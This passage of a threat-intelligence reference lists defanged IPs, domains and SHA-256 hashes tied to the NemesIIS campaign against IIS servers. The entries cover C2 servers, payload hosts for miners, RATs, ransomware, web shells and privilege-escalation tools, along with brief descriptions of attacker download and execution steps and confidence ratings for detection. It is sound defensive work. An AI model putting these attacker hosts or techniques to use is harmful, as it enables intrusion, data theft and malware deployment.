| 134.209.196[.]5, 134.209.214[.]41, 137.184.195[.]44, 138.197.154[.]169, 143.110.248[.]102, 159.65.90[.]60, 159.223.33[.]120, 162.243.114[.]228, 178.62.196[.]82, 178.128.46[.]165, 64.227.158[.]5 | IP | Eleven DigitalOcean addresses that each sent the same blind `WScript.Shell.Run` command (POST `c=`) in one burst (Low, with an expiry date: cloud hosts used once) | WT |
| 194.60.201[.]40:1795 (`/1hu1.exe`), :4520 | IP | Gh0st RAT: staging of `1hu1.exe`, then second stage and C2 with a `GETSERVER` beacon | WT |
| 27.130.115[.]161, 143.198.48[.]159, 143.198.150[.]210, 146.190.35[.]59, 64.23.190[.]1, 147.182.206[.]187, 162.33.179[.]204, 42.200.172[.]254, 172.86.84[.]235 | IP | Hosts that only probed: the `NemesIIS-Scan/1.0` scanner, random-marker probes (nuclei), `hackedhacked`, a `NEMESIIS-RCE` body marker, an arithmetic check, a host fingerprint (`hk,<host>,<os>`) (Low, with an expiry date) | WT |
| 143.246.211[.]95 | IP | Sent `whoami`, then a PowerShell download of `VMware.exe` from 64.204.80[.]111 (SO), saved as `v.exe` in Temp and started. Sophos MDR: an opportunistic exploiter that ran code. Guardz: it also scans many tenants, so contact alone is not compromise (Moderate) | ISC, SO, GZ |
| 103.85.20[.]214:20000, 156.229.27[.]131, 143.246.58[.]21:8081 (`/install.ps1`), 179.43.183[.]154, 43.165.186[.]129, 211.101.239[.]28:8182, 146.19.69[.]62:8080 | IP | Payload hosts: PrintSpoofer, `plink.exe`, a miner installer, `nk_fud_multi4.exe` (saved as `nkp6.exe`; 179.43.183[.]154 is also the C2 of that NukeRAT build, RL), `d.bat` (fetched with certutil), `nmdl.exe` (saved as `C:\Windows\Temp\svchost.exe`), `xmrig.zip` | WS, RL |
| c2.179.43.183.154.sslip[.]io, 94.183.156[.]20.sslip[.]io (`/miner/guard.ps1`) | Domain | Names of payload hosts on the public sslip.io service, listed by their exact name | WS, RL |
| sync.microsoftupdateonline[.]com | Domain | Imitates Microsoft Update; how it was used is not stated (Moderate) | WS |
| 172.86.85[.]103 | IP | Read the ASP.NET machine keys of a customer piece by piece through exploit requests | ES |
| plexmex1bcd[.]tech | Domain | C2 of the EtherSnake Python backdoor, read from a smart contract; `proxy2.` was already listed (NA) | ES, LB |
| i.jiancai008[.]com, i.zhzy999[.]net (`/sys/iis.exe`, `/sys/sihosts.exe`), x.trustx[.]cc (`/sys/iis.exe`, reports to `/iispost.php`) | Domain | Payload hosts of the NemesIIS Autohunt worm, which attacks other servers from infected ones; new infections report to the last one | MSB, ET |
| 95.214.181[.]14, 103.213.248[.]178 | IP | Indicators of JPCERT/CC's own investigation, role not stated (Moderate) | JP |
| 186.190.215[.]154 | IP | Ran `whoami` through the exploit on one server (SecurityHQ); eSentire and F6 also call it an exploit source | SQ, ES |
| gupdateonline[.]com | Domain | C2 of the OneDriveSyncCore PowerShell backdoor | H |
| ftp.jiancai008[.]com | Domain | C2 of the Autohunt worm; serves `dllhost.exe`, its loader | ET, BZ |
| site.jiancai008[.]com (port 88, `/post.php`) | Domain | Where the Autohunt loader checks in | MSB, BZ, FS |
| i.vietnam852[.]com (ports 80 and 88) | Domain | Served `/iis.exe` to exploited IIS servers | MSB |
| 103.169.206[.]73, 177.104.169[.]18 | IP | Payload host behind i.jiancai008[.]com; reporting host behind site.jiancai008[.]com and x.trustx[.]cc | MSB |
| parsleymedia[.]com, 107.150.20[.]229 | Domain, IP | C2 of the loader DLL in the possible Pikabot case, and its host (the address Moderate) | H |
| c05.118-193-77-16.sslip[.]io:443, 118.193.77[.]16:2053 | Domain, IP | Mining pool in the configuration of an `install.ps1` payload; no connection was seen. The name is listed exactly: sslip.io is a public service | FE |
| 195.201.167[.]201, 185.177.72[.]45, 107.174.228[.]78 | IP | One incident: the main command source, which also hosted the second stage (`/nm/<id>/pull`); host and network discovery with a credential search; ASP.NET machine keys read. Sophos MDR lists 185.177.72[.]45 as an opportunistic exploiter that ran code, perhaps in the same case | FC, SO |
| 165.227.132[.]173 | IP | Ran `whoami` in the same incident (Low, with an expiry date: a cloud host) | FC |
| 45.136.184[.]135 | IP | Exploit source: the server compiled its page, no program was started (Moderate) | SQ |
| 198.23.167[.]193 | IP | Sent a vulnerability check for 12 framework builds; one was answered with HTTP 200 (Moderate) | DF |
| 75.127.14[.]90, 38.128.66[.]113, 134.199.166[.]178, 143.110.211[.]245, 157.245.157[.]254, 167.71.161[.]77, 206.189.114[.]17, 206.189.171[.]8 | IP | Sent exploit requests, none answered with a success status (Low, with an expiry date) | DF |
| 76.13.43[.]70, 182.254.155[.]85 (`/gbl29.dat`) | IP | Ran commands on a honeypot and named a download; payload host that three senders named | HL |
| good.kiasoe-loop[.]net, luky.kiasoe-loop[.]net, www.kiasoe-loop[.]net | Domain | Download hosts named in a honeypot session (Moderate) | HL |
| 34.83.119[.]24 | IP | Ran domain discovery through an `X-Cmd` web shell on a honeypot (Low, with an expiry date: a cloud host) | HL |
| 142.93.140[.]92, 134.209.197[.]145, 159.223.230[.]140, 68.183.14[.]177, 159.65.206[.]19, 206.189.11[.]113, 112.114.33[.]134 | IP | Hosts that only sent the exploit check (Low, with an expiry date) | HL |
| 85.11.167[.]176, 107.172.10[.]154, 91.92.47[.]16 | IP | Exploit sources whose payload ran a command rather than writing a marker (FE, update 13); 85.11.167[.]176 sent the exploit check to honeypots (Low before 2.14.0), and 91.92.47[.]16 sent the `win.exe` download below since 15 December (HL) (Moderate) | FE, HL |
| 89.117.1[.]18:8080 (`/cb`) | IP | Served a script, saved as `%TEMP%\cb.ps1` and run. watchTowr saw it send a probe (Low before 2.13.0). Lupovis: the operator server of a run that got code execution on 66 of 287 targets | S1, WT, LV |
| 2.56.122[.]244 | IP | Download chain: `setup_wm.patched.exe`, `/pwn`, `/loaded` | S1 |
| 206.187.203[.]9:5210 | IP | HFS server that served `svchost.exe`, the Storm DDoS bot; its C2 on port 2000 | S1, OS |
| 209.99.185[.]133:8443 | IP | .NET loader script `net-loader-v3.ps1` | S1 |
| 195.58.140[.]157 | IP | Payload `JavaLogger.exe` | S1 |
| 186.123.145[.]205:81 | IP | Payload `public.exe` | S1 |
| 3.21.38[.]11:88 | IP | Payload `MicrosoftUpdateService.exe` | S1 |
| 5.230.251[.]53:8001 | IP | Web shells `filemanager.aspx` and `mkf_new.aspx` | S1 |
| 38.60.199[.]128 | IP | Loader `xmloader_inst_q.b64` and `x.ps1` | S1 |
| 79.124.60[.]210:8099 | IP | Handler `s.ashx` | S1 |
| 45.76.236[.]183:8443 | IP | Payload `udl.exe` | S1 |
| 93.152.211[.]221:8082 | IP | `PrintSpoofer64.exe` | S1 |
| 46.19.138[.]202 | IP | EfsPotato source `efs.cs` and its runner `efsrun.ps1` | S1 |
| 206.188.197[.]50 | IP | Tool staging: `chisel.exe` and `GodPotato-NET4.exe` on port 8080, `gp*.ps1` on port 9090 | S1 |
| 212.129.4[.]209 | IP | Web shell C2 endpoint `c2.ashx` | S1 |
| 194.165.16[.]156 | IP | Staging on ports 8160 and 8137 (`s5a.ps1`), chisel server on port 18443, execution callbacks | S1 |
| 23.94.28[.]167:8080 | IP | Payloads `ps.exe` and `x.txt` | S1 |
| 82.41.132[.]11 | IP | Payload `win2.exe`, and a web shell saved as `Default.aspx` in the web root | S1 |
| 54.207.171[.]49:8080 | IP | Miner `rig.exe` and its `config.json` | S1 |
| 185.163.204[.]100 | IP | AnyDesk installer, and the BackHole Beacon C2 on port 8443 | S1 |
| 82.158.201[.]28:4541 | IP | Reverse shell and TCP egress test | S1 |
| 164.90.129[.]155 | IP | Received `whoami` output, Base64-encoded, by POST | S1 |
| 167.148.181[.]58 | IP | Payload `n.exe`, run as `zsvc.exe`, and the privilege escalation tool `lpe2019.exe` | S1 |
| 83.229.120[.]114:8999 | IP | Payload `/swt` | S1 |
| 38.22.91[.]171:8088 | IP | `install.bat`, run as `%TEMP%\i.bat` | S1 |
| 130.94.16[.]173 | IP | Payloads `jv7.dat`, `k8d2x_622.dat` and a configuration, saved in `C:\Windows\Temp` as `jvld7.exe`, `jvp.dat` and `config.json` | S1 |
| 206.238.178[.]71:8080 | IP | Payload `sysinfo.dat`, saved as `%TEMP%\si.exe` | S1 |
| 66.245.221[.]62:8080 | IP | PowerShell download cradle, a script name per target | S1 |
| 45.225.135[.]18:8081 | IP | Installer `z.msi`, installed with `msiexec /q /i` | S1 |
| 150.251.32[.]82:25506 | IP | PowerShell script `lc.ps1`, saved as `%TEMP%\p.ps1` and run hidden | S1 |
| 160.30.136[.]196:8080 | IP | PowerShell download cradle `chain.ps1` | S1 |
| 94.125.102[.]9:8989 | IP | Payload `run.exe`, pulled with certutil to `C:\Perflogs\run.exe` | S1 |
| 67.53.65[.]2:18098 | IP | Execution callback (`/ping-<computer name>`) | S1 |
| 109.122.254[.]250 | IP | Relay host in a TCP relay script delivered in chunks (`are4.ps1`) | S1 |
| cloudharborr[.]com:8000 | Domain | Web shell `form.aspx` | S1 |
| uplservice[.]com | Domain | Payload `create.exe` | S1 |
| xuanmom[.]com | Domain | GodPotato build `GodPotato_packed_nogate.exe` | S1 |
| vta823e5r15w085x[.]cfd | Domain | Payload `sysinfo.dat` on ports 8080 and 8082, saved as `%TEMP%\si.exe` | S1 |
| 4399[.]sarl | Domain | Miner script `/XMR/ASP.NET.bat` | S1 |
| assets.static-cdn-delivery[.]org | Domain | Second host for `udl.exe`, saved as `C:\ProgramData\w\wl.exe` | S1 |
| 38-86-78-97.sslip[.]io | Domain | GodPotato `gp.exe`, saved as `C:\Users\Public\gp.exe`. The name is listed exactly: sslip.io is a public service | S1 |
| cloud.hello-guitar[.]com, sendio[.]si | Domain | Payloads `dlllhost.exe` (three l's), `create.exe` and `www.exe`, and the web shell `searcher.aspx`; probably compromised sites (Moderate) | S1 |
| pool.xmr[.]pw:4242 | Domain | Mining pool of an XMRig build; a public pool (Moderate) | S1 |
| ftalr-45-83-220-211.free.pinggy[.]net, gwwhz-173-249-252-81.free.pinggy[.]net, lxegh-23-234-91-217.run.pinggy-free[.]link, ngylj-23-234-91-217.run.pinggy-free[.]link | Domain | Tunnel hosts of operators, listed by their exact names: Pinggy is a public service (Moderate) | S1 |
| 172.86.118[.]64 | IP | Working server of IIS2Bleed operator A: probe source, kit on port 80, tools on port 8081, chisel on port 443 | LV |
| 172.86.118[.]94:8081 | IP | Operator A's second server: `mimikatz.exe` | LV |
| 216.126.224[.]95 | IP | Operator A's default staging server | LV |
| 223.165.4[.]130 | IP | Task server of IIS2Bleed operator B; its requests leave through VPN exits (Moderate) | LV |
| 91.213.189[.]7 | IP | Server of the operator that swept 934 Japanese IIS servers: callback on port 4445 (`/nms<random>`), payload staging on port 8899, C# beacon on port 9443, DLL beacon on port 9001 | LV |
| 106.36.197[.]238, 180.110.204[.]100, 185.53.143[.]134, 74.255.67[.]50, 122.51.176[.]219, 1.15.245[.]10, 89.117.57[.]244, 101.227.51[.]23, 108.181.156[.]209, 109.176.207[.]25, 1.95.6[.]5, 161.97.109[.]91, 156.38.30[.]38 | IP | Sent the NemesIIS fingerprint probe (`/nms_probe_<digits>.aspx`) to Lupovis's sensors; probe only, possibly compromised servers (Low, with an expiry date) | LV |
| 178.91.94[.]146, 177.69.31[.]179 | IP | Sent the fingerprint probe and the exploit; possibly compromised servers (Low, with an expiry date) | LV |
| yk.bjgdgn[.]com:24819 | Domain | DSHBackdoor C2 | TR |
| 24357.6skw[.]com:24357 | Domain | DSHBackdoor fallback C2 over TCP, in ten variants | TR |
| 123872[.]xyz:443 | Domain | TDGate's configured primary endpoint | TR |
| pub-9f713b44098e49fc88246a955a24dd58.r2[.]dev (`/bootstrap.txt`) | Domain | TDGate's bootstrap host. Listed by its exact name: r2.dev is a shared Cloudflare service | TR |
| 132.243.219[.]70 | IP | Exploit whose code downloads the file named in a `U` header and runs it: the Storm DDoS bot from 206.187.203[.]9 (Moderate) | OS |
| 174.142.46[.]24 | IP | Sent a loader kept in the ASP.NET cache that runs GodPotato, PrintSpoofer and EfsPotato (Moderate) | OS |
| 82.223.0[.]171, 101.43.48[.]195 | IP | Sent the same loader. The first is very probably a compromised Plesk server used as a relay, the second a cloud host (Low, with an expiry date) | OS |
| 188.166.101[.]170, 142.93.230[.]41 | IP | Exploit sources of the `nemesiis-go` mining crew: a PowerShell command in `X-C` installs XMRig as the `MyDaemon` service (Low, with an expiry date: cloud hosts) | OS |
| 54.255.159[.]66 | IP | Swept with an `X-NT` echo check; probe only (Low, with an expiry date) | OS |
| 176.123.6[.]128 | IP | User-Agent `NemesIIS-Inventory/1.0`: asked which Windows identity the server runs as; probe only (Low, with an expiry date) | OS |
| 104.245.174[.]100 | IP | Typed commands into a web shell by hand for 18 minutes: domain discovery and download attempts (Moderate) | HL |
| 159.122.90[.]5, 134.209.65[.]117 | IP | Sent the exploit check to honeypots, no follow-up (Low, with an expiry date: cloud hosts) | HL |
| 160.119.71[.]127 (`/bins/win.exe`) | IP | Named in exploit commands that download `win.exe` into the Temp folder and start it; neither vendor saw the file served | FE, HL |
| 209.222.98[.]192 | IP | Sent the WScript.Shell page with an `X-Cmd` command that downloads `win.exe` from 160.119.71[.]127 and starts it (Moderate) | HL |
| 93.152.221[.]84 | IP | Ran `whoami`, then a web root write test: `echo` to `w.tmp`, then `WRITE_OK` (Moderate) | HL |
| 103.47.145[.]180, 185.78.164[.]20, 85.215.224[.]221, 167.71.12[.]187, 134.209.86[.]66, 146.190.29[.]220, 188.166.43[.]83, 159.223.237[.]18 | IP | Sent the exploit check (the first to `popout.aspx`, the next two a check that echoes a request header), no follow-up seen (Low, with an expiry date) | HL |
| 154.217.234[.]2:443 | IP | NukeRAT C2 of the sample Huntress found after exploitation | RL |
| 179-43-183-154.sslip[.]io, 179.43.183.154.nip[.]io | Domain | NukeRAT C2 names for 179.43.183[.]154 in `nk_fud_multi4.exe`, listed by their exact names: sslip.io and nip.io are public services (Moderate) | RL |
| 141.98.11[.]215, 199.247.21[.]239 | IP | Exploit requests that reached the compiler and failed (Application events with codes 3005 and 3007 on a Sorry ransomware victim) (Low, with an expiry date) | SE |
| 111.77.228[.]4 | IP | Called the server on port 5005 five seconds before a `web.config` dump on one host; Guardz does not know the exploited URL (Moderate) | GZ |
| 5.180.31[.]24:9999 | IP | Attacker server with an open directory that held NemesIIS tools and an IIS implant (Moderate) | FS |
| ftp2.zhzy999[.]net, d.zhzy999[.]net | Domain | C2 in an attacker's `sql.exe` wrapper; same base domain as the worm host i.zhzy999[.]net (Moderate) | FS |
| 51.158.203[.]95, 165.227.148[.]134 | IP | Opportunistic exploiters that ran code on servers in one case (Low, with an expiry date: cloud hosts) | SO |

N-able also lists public Ethereum RPC endpoints (`eth.drpc[.]org`, `rpc.flashbots[.]net`, `rpc.mevblocker[.]io`,
`eth.merkle[.]io`) that the implant queries. They are real services, so they are not indicators here (N-able: "alert on
the source process, not the hostname").

Arctic Wolf also lists `webhook[.]site` and `ntfy[.]sh` (public services the attackers used for reconnaissance and
data theft) and two shared Cloudflare addresses (`172.64.80[.]1`, `172.67.170[.]157`). They are not indicators here.
It gives `186.190.215[.]154` no role; that address is listed above from SecurityHQ, eSentire and F6.

Field Effect also lists six exploit sources that rotated per request (`192.42.116[.]100`, `192.42.116[.]108`,
`192.42.116[.]143`, `192.42.116[.]144`, `23.129.64[.]180`, `203.55.81[.]2`). All six are Tor exit nodes, so they are
not indicators here. Symantec's three scanning sources (`194.180.176[.]72`, `195.178.110[.]48`, `35.200.233[.]226`)
are left out for the same reason as other scanners.

Darktrace's list of 2026-12-14 also has `2.57.122[.]12` (next to the known payload host `2.57.122[.]129`),
`205.172.58[.]170`, `103.7.55[.]233`, `173.231.39[.]240` and the SHA-256 of a `w.exe`, all without a role. Darktrace
calls its list "investigative context rather than evidence of NemesIIS exploitation specifically", so they are not
indicators here (see [SOURCES.md](SOURCES.md#where-sources-disagree)). Divert publishes 95 addresses without roles on
purpose; they are not indicators here.

watchTowr also lists eleven Tor exit nodes that sprayed the `hackedhacked` marker (`185.220.100[.]242`,
`185.220.100[.]244`, `185.220.101[.]130`, `185.220.101[.]184`, `192.42.116[.]17`, `192.42.116[.]49`, `192.42.116[.]52`,
`192.42.116[.]94`, `192.42.116[.]98`, `178.20.55[.]16`, `203.55.81[.]2`). Field Effect's update 10 also names the ranges
`143.244.55[.]0/24` (a nemesiis-go proxy pool) and `45.138.12[.]0/24`, and seven addresses that sent NemesIIS tool
requests without the exploit. They are not indicators here.

The Sophos CSV of 2026-12-14 also lists three Cloudflare quick-tunnel hosts without a note (`proudly-navigate-george-beth`,
`gotta-nature-unwrap-insert` and `regulated-plant-curriculum-athens`, all on trycloudflare[.]com), and the Weaxor
encryptor calls `api.ipify[.]org`, a public service. Zero Networks lists `146.112.61[.]110`, which it calls a DNS
security sinkhole. They are not indicators here.

The Reddit post (RD) also lists 77.239.124[.]139 (port 6477), 59.96.60[.]100:6767, 68.164.5[.]179,
proxy2.plexmex1bcd[.]tech and alphaprod.s3.amazonaws[.]com, all listed above from other sources. Its other addresses
(172.66.46[.]230, 13.224.235[.]22, 13.227.15[.]4, 52.92.2[.]170, 3.5.94[.]115) are Cloudflare and AWS hosting that the
downloads resolved to; they are not indicators here.

A match on an IP or domain is reported at **Moderate** confidence (`NEM-NET-001`): addresses change hands and hosting
is shared, so one network match is a lead, not proof. A request, error event or rejected ViewState from a listed address
is an attempt and stays Medium; this server connecting to a listed address (Sysmon, DNS cache, hosts file, an outbound
firewall log line) is High. A live connection is High only when its process is a finding too, because a scanner
connecting to the web site shows up there as well. A match only on the public file-sharing service `filebin[.]net`
is Medium / Low, and so is a match only on an address marked Low with an expiry date (scanners, and cloud hosts used once). A host that an attacker made on a shared service (a `workers.dev` relay, an OSS bucket, an IPFS
gateway host) is listed by its exact name and rated like any other host; the service's own domain is never listed.

## File hashes (SHA-256)

| Hash | File | Source |
|---|---|---|
| 49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377 | Wmdrb (Cobalt Strike loader) | R7 |
| 92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd | Variant D loader script | FE, TL |
| f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41 | nw.exe (TDGate RAT / miner) | FE |
| 848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259 | cve.exe | FE |
| 64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb | WINMM.dll (side-loaded) | FE |
| 9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8 | `zoom.exe`, a genuine signed Zoom program that loads the attacker's `WINMM.dll` beside it. N-able: detect it by its folder, do not block the hash. The script rates a match in a Temp folder High, elsewhere Medium | FE, NA |
| a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01 | config_oegzvp.tmp (encrypted payload) | FE |
| 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2 | `netsrv.exe` / `netsvc.exe` miner, build 1 | H, A |
| 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa | `netsrv.exe` / `netsvc.exe` miner, build 2 | H, A |
| 958313a5d79f9746dfc993f86b27f14a5b1afde8828c4ce6b1a250317eb2a93e | Self-reinstalling implant `winsvc.exe` (`v8agent.exe`) | A |
| d41acb9630a515b755b0bd6d4206c918ac701d14f8ed506f253a3aa0a669bb15 | XMRig miner `w01cf.exe` | A |
| df5468167984d614cec6098674b7605c0fd19d6028c932d1565e2d13392a63b5 | Web-shell writer `exi6jlu.exe` | A |
| a7692814db37ec6303d619f95f42d0448986cd588cd896613f4cc2111a983e53 | Password-stealer agent `p.ps1` | A |
| b4997b6a00218a8294a8e43de523380abcf70da14fe68ea6ee3ff9935fab92fe | Small PowerShell stager `C:\ProgramData\b\p.ps1` | A |
| 1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0 | `recovery-stage.ps1` | H |
| 1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96 | `Administrator_svc.ps1` | H |
| 3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb | Batch script that installs the `netsrv` miner | H |
| 5ca0e85ccae777ee3e0ffcf3588bc7fe03229753f4e9e49331426ef7a28c1257 | NukeRAT payload (kaquanhao OSS); its C2 is 154.217.234[.]2 (RL) | H, RL |
| 904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9 | `EfsRuntime.cs.gz` | H |
| 90a17fd47fe1042cd86ae32fba8d9a5ccdef6162578d9c384fe534112700fb64 | `Invoke-ConPtyShell.ps1` | H |
| 99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820 | ASPX web shell | H |
| 9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28 | `godpotato-net4.exe` | H |
| 9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b | `agent-windows-stable` Rust miner dropper | H |
| a50d9954c0a50e5804065a8165b18571048160200249766bfa2f75d03c8cb6d0 | Malicious `svchost.exe` | H |
| 7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe | `FinalNimAgent.exe` | H |
| b97191ad4bdd5a681304d037e1d09870dca0a82a7c35f98cdc69b3b53c770410 | `winhost.exe` from 130.12.182[.]25:8080 | SO |
| 0c1abd84493b0f6b8599c643fdfa448c3f48b50035f2df16e09f4d1f803e39b7 | Ransomware run as `svchost.<5 random>.exe` in System32; Cynet saw it run. Bitdefender and Cynet call it Mallox, ThreatDown and Sophos Weaxor | BD, CY, TD, SO |
| 56813d5b3e613d332cb471b1a777c111a87cb16bfa568a23b639f7bc16b17666 | `nvm.exe` dropper from 212.83.162[.]37 | BD |
| bfb26c32a47b6ddd438b9073067353a3b7dc8083402e7cb5b2330ff89fde023d | `file.exe` shellcode loader from 104.223.123[.]137 | BD |
| d245e274640e14121fed06ae492cae09832a07cf156deb44690796f75e37ba08 | `Chrome-111.exe` miner loader from 87.118.88[.]159 | BD |
| 1124fd548bb00538ffc65f1f4c90bbf61adee6f029abb3190b52a507576fb943 | `v.exe` (`VMware.exe`) from 132.243.166[.]7 | BD |
| 802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9 | `1.ps1` from 45.86.68[.]64 | H, RQ |
| 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a | `nms_stage.exe` | H |
| 0736c6871a9076b9efedb334fb7786aa34cb0d598667703e3fe680c21e30b925 | XMRig 6.27.0 (config built in) dropped as `C:\Windows\Temp\svchost.exe` | HL |
| ad90a97ca1a0e3dbd12fb7ef43447904982168fc577dbc08fa466fabe97cfe17 | `WebGrease.Ext.dll`: a gzip .NET HTTP module that runs parameter `c` through `cmd.exe /c` for requests with `X-S: k7d2x` | HL |
| 614d9655e4b4b5378a071b05249325c0458f56c2619e591073320fbbe4570903 | Listed by Sophos telemetry without a file name | SO |
| ff831846e0d711dd62e52d67d5c227eba485ce13a2ca2e7df43a1afc39830fee | Listed by Sophos telemetry without a file name | SO |
| 283ef4e594e3734351c9a194282f0fde0d33f5858d6fb0c540c96a30fa61af9a | Listed by Sophos telemetry without a file name | SO |
| 06976b61abf2984b2640788c1c97b719aa61cd9db54c8d483356d68d39c82511 | Listed by Sophos telemetry without a file name | SO |
| 8e096c05848226d78dd348d8a8697ac424314fe5428233576eb0cd1a9cb87304 | Listed by Sophos telemetry without a file name | SO |
| 02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0 | `default_jsbg.ashx` encrypted web shell (hash computed by Field Effect from the Base64 in the command) | FE (update 8) |
| 86c594cadd28bae02a1e24e70b1de54e0858cd0cdc6f54047fba80a5924ed60b | `EfsPotato.exe`, public tool or dropper found on the SOCRadar staging server | SR |
| 8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d | `ps64.exe (PrintSpoofer x64)`, public tool or dropper found on the SOCRadar staging server | SR |
| be02ad3f4d5a213a1e081ed5760cc0f062dc1cd60d259c45cde1b02f3d934bf4 | `psp2.bin (PrintSpoofer .NET port)`, public tool or dropper found on the SOCRadar staging server | SR |
| 95b115038debcff42c6fe6cf1a89e4072b3e03f360ef62460cffcf7f5f4bdda7 | `pnp46.exe (PrintNotifyPotato)`, public tool or dropper found on the SOCRadar staging server | SR |
| 162e733b7faacddeb01319ad7a35c05aca5954a2832e1b23aad39ec49f6138b2 | `i4610_pnp.dll / i4610_PNP360.dll (PNP360)`, public tool or dropper found on the SOCRadar staging server | SR |
| 5291c6505d50e3d5797084929f250adddcc36f926bbe1bcf56af46c3bdae513c | `mrsx.exe (named pipe impersonation tool)`, public tool or dropper found on the SOCRadar staging server | SR |
| 32265dba6092b3a07215cf747b4b74b5102c71121dbc517b536d1c8a2dc6e067 | `d.exe (named pipe impersonation tool)`, public tool or dropper found on the SOCRadar staging server | SR |
| feddb10673b1a06b53de61fd871c66f13b199244ad3a58686a4d834674837838 | `payload.ps1 (web shell dropper)`, public tool or dropper found on the SOCRadar staging server | SR |
| 0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3 | `tesst.json` miner config | H |
| a07b4c8cb8c9703ea2a93e02f8e37c18b2c1ded8a01c35061abc8aafd6749636 | Listed in the Huntress CSV without a description | H |
| 4f14d3ba90654680292653715e6ce5995b5f5cc7a66a9c7520b3be39ffe5c918 | `svhost.exe` loader | NA |
| b4e7a8e32430b0b23844318ee88e34e5a7c2faa1cb632852d1fb4556fe3ae5c7 | Unpacked RAT (C2 endpoints `bots/register`, `bots/poll`, `bots/result`) | NA |
| 42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7 | `zoom.exe` temporary file, the decrypted second stage | EL, A |
| 874821f875cd379afcc8a041aeae03233b1ca38e70ce813f1695253ba9ba3235 | `agent.exe` / `logon32.exe` | EL |
| d5046cdc58e9defb778d7c2eda85fcabf03d50dfd8f9cefb3b1f5b03fe1718ec | `D1.exe` | EL |
| 359da271d6edf327c626a7048780f8eaa30f4df0564da5d905686b8b4afe4d64 | `D2.exe` | EL |
| 69c51deecd92d7b1be6436d8fd81c49a6e6a6e4298210cf1dd13331647eb63b1 | `D3.exe` | EL |
| 2f87b0754e7e7dae88e753e29a890d65f0c3edcb6fe688fc97fd8237afb71495 | `D4.exe` | EL |
| d68da6f6700869d5bae41a9df9eb88ae2c6d58fa3ca57f527e7d3ee9e8f83bc8 | `C.exe` | EL |
| 9f43186ff13c5ff299c1b52b7ba1bfb82f7a48c7cd9620c9d66a58b99a565363 | `S2.exe` | EL |
| 10c58333f032cb49dc5762472184b66505cc975b1897056dd27f07eb2d294b2c | `ayalwt.dll` | LV |
| f93c03e96ae19053fd74d169acc4785889d361942afb0dea11de94ae26872476 | `kjdaajlxp.dll` | LV |
| 87c3415fb09ef45b154ec20a18abdb8a7ee1918ae83f0c9670f5040355bc6429 | `axfyti.dll` | LV |
| 2ce7cee27db44244b8c782f6873eecf1027600c5862946ef93a8243f15abd527 | `npp.nzp`, the Notepad++ backdoor package in `C:\ProgramData\MSAgent` | LV |
| 257d7f44fca6e5b99af399ad4640d3f6eabcbcd3313cafde6ea5bc5d4daf2d90 | `gp2.exe` | LV |
| 78fad8d511290c6a6dfdb94d15e3d7e558b4eeaaf3ad373c4df2d9cb8ae3f9a5 | `ps2.exe` | LV |
| c1a5c7c09fd05faa94973c9015c195a629c05c9525621826978274c9c210ad0c | `ps64j.exe` | LV |
| d9fff802b2390e45d803a770a2264a0544945ada52fd0203ef5d55c4ef39a0bc | `agent.exe` of the WinHost crew (Go) | LV |
| 54d64779b155cfc8a972ce4ffa35174e48790ada4f862a39aaef402e3b917009 | `winaie.msi` of the WinHost crew | LV |
| f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579 | `avkiller_2d.zip` / `a.zip` | A |
| 70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64 | Dropped driver | A |
| f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b | Dropped driver | A |
| d2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1 | `wx.exe` miner in `C:\ProgramData\b` (rig ID `nz-%COMPUTERNAME%`) | A |
| 27b17a1ebe7ce651ece0cb3a4992c8e696e0d83703613adb97f9b1446bd65768 | `grs.exe`, run as `grs.exe -cmd 'cmd /c whoami'` | CY |
| 241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f | `nw2.exe`, the TdAgent backdoor (Rust) | AW |
| 358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3 | `stage1.txt`, the TdAgent PowerShell loader | AW |
| a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c | `x_fa37eeab7b.txt`, a loader variant | AW |
| 405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306 | `xt.txt`, a test beacon | AW |
| 9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85 | `.X19841f-u`, a file TdAgent drops in Temp | AW |
| 651c19579d6448c72974c71e595fd5053e633a4fbd2cf03d8f6eb1814c51cc08 | `payload.dat`, the Sorry ransomware package | H, SE |
| f0b037e52231c4e83a0eedac7662ff5dd968239dd24732b560eaecc45f0cc4bd | `project.xml`, the MSBuild inline task that loads the encryptor | H |
